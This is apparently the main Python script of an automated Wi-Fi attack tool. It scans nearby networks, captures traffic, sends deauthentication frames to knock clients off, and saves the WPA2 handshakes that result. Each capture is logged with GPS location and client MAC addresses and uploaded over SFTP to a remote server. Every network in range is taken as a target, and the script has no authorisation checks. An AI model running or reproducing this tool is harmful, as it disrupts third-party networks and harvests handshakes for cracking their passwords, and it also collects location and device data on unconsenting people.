#!/usr/bin/env python3
"""
WPA2 Handshake Capture Client
Main entry point that orchestrates all functionalities
"""

import argparse
import time
import logging
from pathlib import Path

# Import all modules
from config import Config
from scanner import WiFiScanner
from deauth import DeauthController
from capture import CaptureManager
from geolocation import GeolocationProvider
from csv_logger import CSVLogger
from sftp_uploader import SFTPUploader

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)


def main():
    """Main function"""
    parser = argparse.ArgumentParser(description="WPA2 Handshake Capture Client")
    parser.add_argument('interface', help='Wireless interface (e.g., wlan0mon)')
    parser.add_argument('--config', default='client_config.yaml', help='Configuration file')
    args = parser.parse_args()
    
    # Load configuration
    config = Config(args.config)
    config.data['interface'] = args.interface
    
    # Setup logging
    log_dir = Path(config.get('paths.logs_dir', './logs'))
    log_dir.mkdir(parents=True, exist_ok=True)
    
    log_file = config.get('logging.file_path', './logs/client.log')
    file_handler = logging.FileHandler(log_file)
    file_handler.setFormatter(logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s'))
    logger.addHandler(file_handler)
    
    if config.get('logging.console', True):
        console_handler = logging.StreamHandler()
        console_handler.setFormatter(logging.Formatter('%(levelname)s - %(message)s'))
        logger.addHandler(console_handler)
    
    logger.info("Starting WPA2 Handshake Capture Client")
    logger.info(f"Interface: {args.interface}")
    
    # Initialize components
    scanner = WiFiScanner(args.interface, config)
    deauth = DeauthController(args.interface, config)
    capture_mgr = CaptureManager(args.interface, config)
    geo_provider = GeolocationProvider(config)
    csv_logger = CSVLogger(config.get('metadata.file', './metadata.csv'))
    sftp_uploader = SFTPUploader(config)
    
    # Start SFTP uploader
    sftp_uploader.start()
    
    # Get already captured BSSIDs
    captured_bssids = csv_logger.get_captured_bssids()
    
    try:
        while True:
            # Scan for networks
            logger.info("Scanning for networks...")
            networks = scanner.scan_networks()
            
            for network in networks:
                # Skip if already captured
                if network.bssid in captured_bssids:
                    logger.info(f"Skipping {network.ssid} - already captured")
                    continue
                
                # Check signal threshold
                #if network.signal_dbm < config.get('scanning.signal_threshold', -70):
                #    logger.info(f"Skipping {network.ssid} - signal too weak: {network.signal_dbm} dBm")
                #    continue
                
                logger.info(f"Processing target: {network.ssid} ({network.bssid})")
                
                # Get geolocation
                location = None
                if config.get('geolocation.enabled', True):
                    location = geo_provider.get_location()
                
                # Try to get client MAC from network info (if available)
                client_mac = None
                if network.clients and len(network.clients) > 0:
                    client_mac = network.clients[0]  # Use first client if available
                    logger.info(f"Targeting specific client: {client_mac}")
                else:
                    logger.info("No specific client found, using broadcast deauth")
                
                # Start capture FIRST (before deauth)
                logger.info(f"Starting handshake capture for {network.ssid}...")
                capture_file_path = capture_mgr.start_capture(network)
                
                if not capture_file_path:
                    logger.error(f"Failed to start capture for {network.ssid}")
                    continue
                
                # Wait 1-2 seconds to ensure airodump-ng is listening
                capture_setup_delay = config.get('capture.setup_delay', 2)
                logger.info(f"Waiting {capture_setup_delay} seconds for capture to initialize...")
                time.sleep(capture_setup_delay)
                
                # Now deauth while capturing
                logger.info(f"Deauthenticating client on {network.ssid}...")
                deauth_success = deauth.deauth_client(network.bssid, client_mac)
                
                if deauth_success:
                    # Continue capturing for the full timeout duration
                    # (we already waited setup_delay, so subtract that)
                    capture_timeout = config.get('capture.timeout', 60)  # Increased default
                    remaining_time = max(1, capture_timeout - capture_setup_delay)
                    logger.info(f"Continuing capture for {remaining_time} seconds...")
                    time.sleep(remaining_time)
                else:
                    logger.warning(f"Deauth failed, but continuing capture...")
                    # Still wait a bit in case handshake occurs naturally
                    time.sleep(config.get('capture.timeout', 60))
                
                # Stop capture and get the file
                capture_mgr.stop_capture()
                capture_file = capture_mgr.capture_handshake(network, client_mac, capture_file_path)
                
                if capture_file:
                    # Validate handshake
                    valid = False
                    if config.get('capture.validate_immediately', True):
                        valid = capture_mgr.validate_handshake(capture_file)
                        logger.info(f"Handshake validation: {'VALID' if valid else 'INVALID'}")
                    else:
                        valid = True
                    
                    if valid:
                        # Log to CSV
                        csv_logger.log_capture(
                            ssid=network.ssid,
                            bssid=network.bssid,
                            channel=network.channel,
                            signal_dbm=network.signal_dbm,
                            client_mac=client_mac or '',
                            capture_file=str(capture_file),
                            valid_handshake=True,
                            latitude=location.latitude if location else '',
                            longitude=location.longitude if location else '',
                            geo_source=location.source if location else '',
                            geo_accuracy=location.accuracy if location else '',
                            uploaded=False,
                            upload_status='pending',
                            status='success'
                        )
                        
                        # Queue for upload
                        if config.get('sftp.enabled', False):
                            sftp_uploader.queue_upload(capture_file)
                        
                        # Mark as captured
                        captured_bssids.add(network.bssid)
                        logger.info(f"Successfully captured handshake for {network.ssid}")
                    else:
                        logger.warning(f"Invalid handshake for {network.ssid}")
                        # Delete invalid capture
                        try:
                            capture_file.unlink()
                        except:
                            pass
                else:
                    logger.warning(f"No capture file created for {network.ssid}")
            
            # Wait before next scan
            scan_interval = config.get('scanning.scan_interval', 5)
            logger.info(f"Waiting {scan_interval} seconds before next scan...")
            time.sleep(scan_interval)
            
    except KeyboardInterrupt:
        logger.info("Stopping client...")
    finally:
        sftp_uploader.stop()
        logger.info("Client stopped")


if __name__ == '__main__':
    main()
